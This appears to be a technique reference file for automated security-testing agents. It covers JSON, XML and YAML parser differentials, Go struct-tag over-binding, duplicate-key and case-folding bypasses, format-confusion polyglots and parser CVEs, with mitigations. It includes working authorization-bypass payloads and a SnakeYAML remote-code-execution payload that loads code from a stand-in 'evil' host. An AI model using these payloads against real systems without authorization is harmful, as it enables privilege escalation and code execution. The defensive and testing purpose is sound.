---
name: parser_differentials
description: JSON/XML/YAML parser differentials & data-format confusion — a shared technique reference (not a vuln class, no dedicated agent). Two components parse the same bytes differently (front-end vs back-end, proxy-lang vs authz-lang, JSON-vs-XML-vs-YAML), so a security check and the business logic disagree about the same object → authz bypass / privilege escalation / data exfil. Covers Go encoding/json struct-tag over-binding (set IsAdmin), duplicate-key & case-insensitive / unicode-simple-fold matching, cross-service mismatch, format-confusion polyglots (Vault CVE-2020-16250), and the parser/deserializer CVE catalog (SnakeYAML RCE, libyaml double-free, RapidJSON int over/underflow). Read by the auth-family, idor/bfla, mass-assignment, insecure-deserialization, business-logic testers and the API reference. Organized from HackTricks + Trail of Bits.
---

# Parser Differentials & Data-Format Confusion (JSON / XML / YAML)

A **technique**, not a standalone class — applied *by* the auth-family, access-control
(`idor`/`bfla`), `mass-assignment`, `insecure-deserialization`, and `business-logic` testers. The core
idea is the same one behind [[parameter_pollution]] but at the **serializer/parser** layer: **two
components interpret the same bytes differently** — a Go proxy vs a Python authz service, a JSON parser
vs an XML parser, the layer that *validates* vs the layer that *acts*. The risk is usually the
**composition** of parsers + trust decisions, not memory-unsafe parsing itself. Boundary with
[[parameter_pollution]]: that file owns duplicate **HTTP params** and param-level JSON injection; this
file owns cross-**parser**/cross-**service** disagreement, struct-tag over-binding, format confusion,
and the deserializer CVEs.

## 1. (Un)marshaling unexpected fields (Go `encoding/json` struct tags)

Goal: set an exported struct field the app never meant an attacker to control (`IsAdmin`, `Password`,
`Role`). This is the **Go-flavored form of mass assignment** — route confirmed hits to
`mass-assignment-agent` ([[../vulnerabilities/mass_assignment/README]]). Look for these tag bugs:

- **Missing tag = field is still parsed by default** — an un-tagged exported field binds from JSON by
  its Go name:
  ```go
  type User struct{ Username string }   // no tag
  ```
  `{"Username":"admin"}` sets it. Combined with case-insensitivity (§2) even `{"username":...}` works.
- **Incorrect use of `-`** — `json:"-,omitempty"` does **not** block the field; it names the field `"-"`:
  ```go
  IsAdmin bool `json:"-,omitempty"`   // ❌  -> payload {"-": true} sets IsAdmin
  ```
  The correct block is exactly `json:"-"` (no comma). So test `{"-": true}` / `{"-": "..."}` against
  any field you suspect is meant to be server-only.

## 2. Parser differentials (same bytes, different meaning)

Exploit when a **security check** and the **business logic** parse the object differently. Probe each:

- **Duplicate fields** — Go `encoding/json` processes members in order, **last scalar wins** (maps/
  structs may merge). Other parsers reject, keep **first**, or also keep last:
  ```go
  json.Unmarshal([]byte(`{"action":"UserAction","action":"AdminAction"}`), &req)  // req.Action == "AdminAction"
  ```
  If the validator (one parser) sees `UserAction` and the executor (another) sees `AdminAction`, you
  bypass. (Real: **CouchDB** duplicate-key `_admin` bypass.) Note: Go's `DisallowUnknownFields()` does
  **not** reject duplicates — pre-scan for them.
- **Case-insensitivity** — Go matches field names case-insensitively: `{"AcTiOn":"AdminAction"}` binds
  to `Action`. So a check keyed on the exact string `"action"` misses `"AcTiOn"`.
- **Unicode simple-fold collisions** — Go's fold can match non-ASCII to ASCII field names: the **long-s**
  `ſ` collides with `s`, the **Kelvin sign** `K` with `K`:
  ```
  {"Uſername":"admin"}   // may bind to Username
  {"Key":"value"}       // Kelvin K may bind to Key
  ```
  A denylist/validator that string-compares the ASCII key never sees these; the unmarshaler does.
- **Cross-service mismatch (the classic chain)** — a **Go** proxy and a **Python** authz service:
  ```json
  { "action": "UserAction", "AcTiOn": "AdminAction" }
  ```
  Python (case-sensitive, first-wins) authorizes `UserAction`; Go (case-insensitive, last-wins)
  executes `AdminAction`. (Real: **Zoom** XMPP/XML differential; **GitLab 2025** SAML parser-confusion
  auth bypass.) Whenever recon shows a **multi-language / multi-service** stack, this is a prime target.

## 3. Data-format confusion / polyglots (JSON ↔ XML ↔ YAML)

Systems that pick a parser from a client-controllable signal (an `Accept`/`Content-Type` header) or
**fail open** on a parse error can be fed a payload that means different things to each parser:
- **Vault CVE-2020-16250** — AWS auth trusted identity data obtained via **content-type/parser
  confusion** in AWS STS responses: the attacker set `Accept: application/json` + partial body control,
  and Go's **XML** parser parsed it anyway and trusted the injected identity.
- **Triple-parser polyglot** — one blob read three ways:
  ```json
  { "action": "Action_1", "AcTiOn": "Action_2",
    "ignored": "<?xml version=\"1.0\"?><Action>Action_3</Action>" }
  ```
  Go JSON → `Action_2` (case-insensitive + last-wins); a case-sensitive YAML view → `Action_1`; an XML
  parser reaching into the string → `Action_3`. Craft so the **checker** and the **actor** land on
  different values.
- Test: send the **same** logical request with `Content-Type: application/json`, `text/xml`,
  `application/x-yaml`, and mismatched `Accept`; watch for a component that parses a format it
  shouldn't, or fails open.

## 4. Parser / deserializer CVE catalog (2022–2025) — pin the version

Insecure parsing is multi-language. When recon/tech-fingerprint or a dependency manifest shows one of
these, route to `insecure-deserialization-agent` / `dependency-cve-agent` and confirm the version:

- **SnakeYAML deserialization RCE — CVE-2022-1471** (`org.yaml:snakeyaml < 2.0`; Spring-Boot, Jenkins,
  …). Unsafe construction instantiates arbitrary Java classes → gadget → RCE. Global-tag payload (needs
  a compatible `ScriptEngine` provider at the remote URL):
  ```yaml
  !!javax.script.ScriptEngineManager [ !!java.net.URLClassLoader [[ !!java.net.URL ["http://evil/"] ] ] ]
  ```
  Fix: ≥2.0 (SafeLoader default); on older, `new Yaml(new SafeConstructor())`.
- **libyaml double-free — CVE-2024-35325** (`libyaml ≤0.2.5`, C lib behind many bindings). Calling
  `yaml_event_delete()` twice → double-free → DoS / possible heap exploitation. Upstream called it API
  misuse; distros shipped a defensive 0.2.6.
- **RapidJSON integer under/overflow — CVE-2024-38517 / CVE-2024-39684** (Tencent RapidJSON before
  commit 8269bc2, <1.1.0-patch-22). Under/overflow in `GenericReader::ParseNumber()` on crafted numeric
  input; reported EoP impact when opening a crafted file — don't over-generalize to every consumer.

## 5. Testing checklist

For any JSON/XML/YAML endpoint that gates a privileged action:
1. **Struct over-binding** — replay the write adding server-only fields (`IsAdmin`, `role`, `-`) with
   case variants; re-read to confirm persistence (→ `mass-assignment`).
2. **Duplicate keys** — send the security-relevant key twice with benign-then-privileged values (and
   privileged-then-benign); if behavior flips, the checker≠actor.
3. **Case + unicode-fold** — `AcTiOn`, long-s/Kelvin variants of the gating key.
4. **Cross-format** — flip `Content-Type`/`Accept`; try a JSON/XML/YAML polyglot body; watch for
   fail-open or an unexpected parser.
5. **Multi-service tell** — if a proxy and backend are different languages, assume differing parse rules
   and target the seam.
Confirm the disagreement concretely (two observed interpretations of one request), then hand the
resulting effect to the matching class agent.

## 6. Mitigations (for impact framing / reporting)

| Risk | Fix |
|---|---|
| Unknown fields (JSON) | `decoder.DisallowUnknownFields()` |
| Duplicate fields (JSON) | pre-scan/reject duplicates or a strict parser (`DisallowUnknownFields` does **not** catch these) |
| Case-insensitive match (Go) | validate keys before unmarshaling, or a case-sensitive strict decoder |
| XML shape / format confusion | keep `xml.Decoder.Strict`, reject unexpected directives/tokens, validate root/schema, enforce content type |
| YAML unknown keys | `yaml.KnownFields(true)` |
| Unsafe YAML deser | `SafeConstructor` / SnakeYAML ≥2.0 |
| libyaml ≤0.2.5 double-free | upgrade to 0.2.6 / distro-patched |
| RapidJSON pre-patch | compile against ≥ July-2024 RapidJSON |

---

Used by: `auth-bypass`/`oauth`, `idor`/`bfla`, `mass-assignment`, `insecure-deserialization`,
`dependency-cve`, `business-logic`, and the `protocols/api` reference. Sibling of
[[parameter_pollution]] (param-level) — this file is the parser/serializer-level counterpart.
Sources: HackTricks (JSON/XML/YAML Hacking), Trail of Bits (Go JSON decoder). Organized, not authored.
